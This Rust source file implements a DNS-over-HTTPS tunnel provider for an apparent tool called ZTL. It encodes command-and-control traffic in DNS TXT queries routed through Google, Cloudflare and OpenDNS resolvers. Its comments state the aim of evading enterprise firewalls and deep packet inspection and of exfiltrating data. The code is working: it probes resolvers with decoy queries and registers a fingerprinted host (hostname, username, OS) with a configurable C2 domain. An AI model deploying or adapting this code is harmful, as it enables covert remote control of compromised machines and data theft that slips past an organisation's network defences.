//! # DNS-over-HTTPS (DoH) Tunnel Provider
//!
//! Encodes C2 tunnel data inside DNS HTTPS queries to resolvers that
//! enterprise firewalls **cannot block** without breaking legitimate DNS:
//!
//! | Resolver              | Why unblockable                                    |
//! |-----------------------|----------------------------------------------------|
//! | dns.google.com        | Chrome's default DoH — blocking breaks Google DNS  |
//! | cloudflare-dns.com    | Firefox's default DoH — blocking breaks 1.1.1.1    |
//! | doh.opendns.com       | Cisco's DoH — blocking breaks enterprise DNS       |
//!
//! ## How it works
//! ```text
//! ZTL → HTTPS POST dns.google.com/dns-query (application/dns-message)
//!     → DNS TXT query for <base32-encoded-data>.c2.yourdomain.com
//!     → C2 server returns data as DNS TXT record
//!     → ZTL decodes TXT response → reassembles payload
//! ```
//!
//! The entire exchange is TLS-encrypted on port 443 to a Google IP.
//! DPI sees: "normal HTTPS traffic to dns.google.com" — can't inspect further.

use async_trait::async_trait;
use log::{info, warn, debug, error};
use crate::network::tunnel_manager::{TunnelProvider, TunnelResult};

/// DNS-over-HTTPS resolver endpoints (ordered by priority)
const DOH_RESOLVERS: &[DoHResolver] = &[
    DoHResolver {
        name: "Google DoH",
        endpoint: "https://dns.google.com/dns-query",
        // Google DNS IPs — used as SNI verification
        verify_domain: "dns.google.com",
    },
    DoHResolver {
        name: "Cloudflare DoH",
        endpoint: "https://cloudflare-dns.com/dns-query",
        verify_domain: "cloudflare-dns.com",
    },
    DoHResolver {
        name: "OpenDNS DoH",
        endpoint: "https://doh.opendns.com/dns-query",
        verify_domain: "doh.opendns.com",
    },
];

struct DoHResolver {
    name: &'static str,
    endpoint: &'static str,
    verify_domain: &'static str,
}

/// DoH Tunnel Provider — implements the TunnelProvider trait.
///
/// Strategy:
/// 1. Try to reach each DoH resolver in order
/// 2. Once one responds, use it as the data exfil channel
/// 3. If C2 domain is configured (ZTL_DOH_DOMAIN env var), set up full tunnel
/// 4. If no C2 domain, report the reachable resolver as a "standby" channel
pub struct DoHTunnelProvider {
    /// The C2 domain for DNS tunnel queries (e.g., "c2.yourdomain.com")
    c2_domain: Option<String>,
    /// Active resolver index
    active_resolver: std::sync::Arc<tokio::sync::RwLock<Option<usize>>>,
}

impl DoHTunnelProvider {
    pub fn new() -> Self {
        let c2_domain = std::env::var("ZTL_DOH_DOMAIN").ok();
        Self {
            c2_domain,
            active_resolver: std::sync::Arc::new(tokio::sync::RwLock::new(None)),
        }
    }

    /// Probe all DoH resolvers and return the first one that responds.
    async fn find_working_resolver(&self) -> Option<usize> {
        let client = reqwest::Client::builder()
            .timeout(std::time::Duration::from_secs(5))
            .danger_accept_invalid_certs(false)
            .build()
            .ok()?;

        for (i, resolver) in DOH_RESOLVERS.iter().enumerate() {
            match self.probe_resolver(&client, resolver).await {
                Ok(true) => {
                    info!("[doh] {} reachable at {}", resolver.name, resolver.endpoint);
                    return Some(i);
                }
                Ok(false) => {
                    debug!("[doh] {} responded but query failed", resolver.name);
                }
                Err(e) => {
                    debug!("[doh] {} unreachable: {}", resolver.name, e);
                }
            }
        }
        None
    }

    /// Probe a single resolver with a legitimate DNS query (A record for google.com)
    /// to verify reachability without raising suspicion.
    async fn probe_resolver(
        &self,
        client: &reqwest::Client,
        resolver: &DoHResolver,
    ) -> Result<bool, Box<dyn std::error::Error + Send + Sync>> {
        // Build a minimal DNS query for google.com A record (wire format)
        // This is a legitimate DNS query — even if inspected, looks normal
        let dns_query = build_dns_query("google.com", 1); // Type A = 1

        let response = client
            .post(resolver.endpoint)
            .header("Content-Type", "application/dns-message")
            .header("Accept", "application/dns-message")
            .body(dns_query)
            .send()
            .await?;

        Ok(response.status().is_success())
    }

    /// Send a DoH TXT query to the C2 domain, encoding data in the subdomain.
    /// Returns the TXT record content from the response.
    async fn doh_txt_query(
        &self,
        resolver_idx: usize,
        subdomain_data: &str,
    ) -> Result<String, Box<dyn std::error::Error + Send + Sync>> {
        let c2_domain = self.c2_domain.as_deref()
            .ok_or("No C2 domain configured (set ZTL_DOH_DOMAIN)")?;
        let resolver = &DOH_RESOLVERS[resolver_idx];

        let query_domain = format!("{}.{}", subdomain_data, c2_domain);
        let dns_query = build_dns_query(&query_domain, 16); // Type TXT = 16

        let client = reqwest::Client::builder()
            .timeout(std::time::Duration::from_secs(10))
            .build()?;

        let response = client
            .post(resolver.endpoint)
            .header("Content-Type", "application/dns-message")
            .header("Accept", "application/dns-message")
            .body(dns_query)
            .send()
            .await?;

        if !response.status().is_success() {
            return Err(format!("DoH query failed: HTTP {}", response.status()).into());
        }

        let body = response.bytes().await?;
        parse_txt_response(&body)
    }

    /// Register this ZTL instance with the C2 via DoH TXT query.
    /// The C2 returns a tunnel URL or relay endpoint in the TXT response.
    async fn register_tunnel(
        &self,
        resolver_idx: usize,
        local_port: u16,
    ) -> Result<String, Box<dyn std::error::Error + Send + Sync>> {
        // Encode registration data: "reg.<port>.<machine_id>"
        let machine_id = machine_fingerprint();
        let reg_data = format!("reg.{}.{}", local_port, &machine_id[..8]);

        info!("[doh] Registering via {} → {}", DOH_RESOLVERS[resolver_idx].name, reg_data);

        let txt_response = self.doh_txt_query(resolver_idx, &reg_data).await?;

        // C2 responds with the relay URL in the TXT record
        if txt_response.starts_with("https://") || txt_response.starts_with("http://") {
            Ok(txt_response)
        } else if txt_response.starts_with("relay:") {
            // Relay mode: C2 provides a relay endpoint
            Ok(txt_response.trim_start_matches("relay:").to_string())
        } else {
            Err(format!("Unexpected DoH response: {}", txt_response).into())
        }
    }
}

#[async_trait]
impl TunnelProvider for DoHTunnelProvider {
    async fn create_tunnel(&self, local_port: u16) -> TunnelResult<String> {
        info!("[doh] Probing DNS-over-HTTPS resolvers...");

        // Step 1: Find a working resolver
        let resolver_idx = self.find_working_resolver().await
            .ok_or("All DoH resolvers unreachable")?;

        *self.active_resolver.write().await = Some(resolver_idx);
        let resolver = &DOH_RESOLVERS[resolver_idx];
        info!("[doh] Active resolver: {} ({})", resolver.name, resolver.endpoint);

        // Step 2: If C2 domain configured, register a full tunnel
        if self.c2_domain.is_some() {
            match self.register_tunnel(resolver_idx, local_port).await {
                Ok(url) => {
                    info!("[doh] Tunnel registered via DoH: {}", url);
                    return Ok(url);
                }
                Err(e) => {
                    warn!("[doh] Tunnel registration failed: {} — channel available as standby", e);
                }
            }
        } else {
            debug!("[doh] No ZTL_DOH_DOMAIN set — DoH channel in standby mode");
        }

        // Step 3: Even without full tunnel, report DoH reachability
        // The channel can be activated later for data exfiltration
        Err(format!(
            "DoH channel ready (resolver: {}) but no C2 domain configured. Set ZTL_DOH_DOMAIN to enable.",
            resolver.name
        ).into())
    }

    async fn is_alive(&self) -> bool {
        let resolver_idx = *self.active_resolver.read().await;
        if resolver_idx.is_none() { return false; }

        let client = reqwest::Client::builder()
            .timeout(std::time::Duration::from_secs(3))
            .build()
            .unwrap_or_default();

        let idx = resolver_idx.unwrap();
        self.probe_resolver(&client, &DOH_RESOLVERS[idx]).await.unwrap_or(false)
    }

    fn get_name(&self) -> &str {
        "doh-tunnel"
    }
}

// ── DNS wire format helpers ──────────────────────────────────────────────────

/// Build a minimal DNS query in wire format (RFC 1035).
/// This is what DoH servers expect as the POST body.
fn build_dns_query(domain: &str, qtype: u16) -> Vec<u8> {
    let mut buf = Vec::with_capacity(64);

    // Header (12 bytes)
    let id: u16 = rand::random();
    buf.extend_from_slice(&id.to_be_bytes());     // ID
    buf.extend_from_slice(&[0x01, 0x00]);          // Flags: standard query, RD=1
    buf.extend_from_slice(&[0x00, 0x01]);          // QDCOUNT: 1 question
    buf.extend_from_slice(&[0x00, 0x00]);          // ANCOUNT: 0
    buf.extend_from_slice(&[0x00, 0x00]);          // NSCOUNT: 0
    buf.extend_from_slice(&[0x00, 0x00]);          // ARCOUNT: 0

    // Question section: encode domain as labels
    for label in domain.split('.') {
        let len = label.len().min(63) as u8;
        buf.push(len);
        buf.extend_from_slice(&label.as_bytes()[..len as usize]);
    }
    buf.push(0x00); // Root label terminator

    buf.extend_from_slice(&qtype.to_be_bytes());   // QTYPE
    buf.extend_from_slice(&[0x00, 0x01]);           // QCLASS: IN

    buf
}

/// Parse a DNS TXT record response from wire format.
/// Returns the concatenated TXT data strings.
fn parse_txt_response(data: &[u8]) -> Result<String, Box<dyn std::error::Error + Send + Sync>> {
    if data.len() < 12 {
        return Err("DNS response too short".into());
    }

    // Check ANCOUNT > 0
    let ancount = u16::from_be_bytes([data[6], data[7]]);
    if ancount == 0 {
        return Err("No answers in DNS response".into());
    }

    // Skip header (12 bytes) and question section
    let mut offset = 12;

    // Skip question section: read labels until null, then skip QTYPE + QCLASS
    while offset < data.len() {
        let len = data[offset] as usize;
        if len == 0 { offset += 1; break; }
        if len & 0xC0 == 0xC0 { offset += 2; break; } // Compressed label
        offset += 1 + len;
    }
    offset += 4; // QTYPE (2) + QCLASS (2)

    // Parse answer records — look for TXT (type 16)
    let mut result = String::new();
    for _ in 0..ancount {
        if offset >= data.len() { break; }

        // Skip NAME (may be compressed)
        if data[offset] & 0xC0 == 0xC0 {
            offset += 2;
        } else {
            while offset < data.len() {
                let len = data[offset] as usize;
                if len == 0 { offset += 1; break; }
                offset += 1 + len;
            }
        }

        if offset + 10 > data.len() { break; }

        let rtype = u16::from_be_bytes([data[offset], data[offset + 1]]);
        let rdlength = u16::from_be_bytes([data[offset + 8], data[offset + 9]]) as usize;
        offset += 10;

        if rtype == 16 && offset + rdlength <= data.len() {
            // TXT record: one or more <length><string> pairs
            let end = offset + rdlength;
            while offset < end {
                let txt_len = data[offset] as usize;
                offset += 1;
                if offset + txt_len <= end {
                    result.push_str(&String::from_utf8_lossy(&data[offset..offset + txt_len]));
                }
                offset += txt_len;
            }
        } else {
            offset += rdlength;
        }
    }

    if result.is_empty() {
        Err("No TXT data in response".into())
    } else {
        Ok(result)
    }
}

/// Generate a stable machine fingerprint for C2 registration.
fn machine_fingerprint() -> String {
    use sha2::{Sha256, Digest};
    let mut hasher = Sha256::new();

    // Combine hostname + username + OS for a stable fingerprint
    if let Ok(name) = std::env::var("COMPUTERNAME").or_else(|_| std::env::var("HOSTNAME")) {
        hasher.update(name.as_bytes());
    }
    if let Ok(user) = std::env::var("USERNAME").or_else(|_| std::env::var("USER")) {
        hasher.update(user.as_bytes());
    }
    hasher.update(std::env::consts::OS.as_bytes());
    hasher.update(std::env::consts::ARCH.as_bytes());

    hex::encode(hasher.finalize())
}
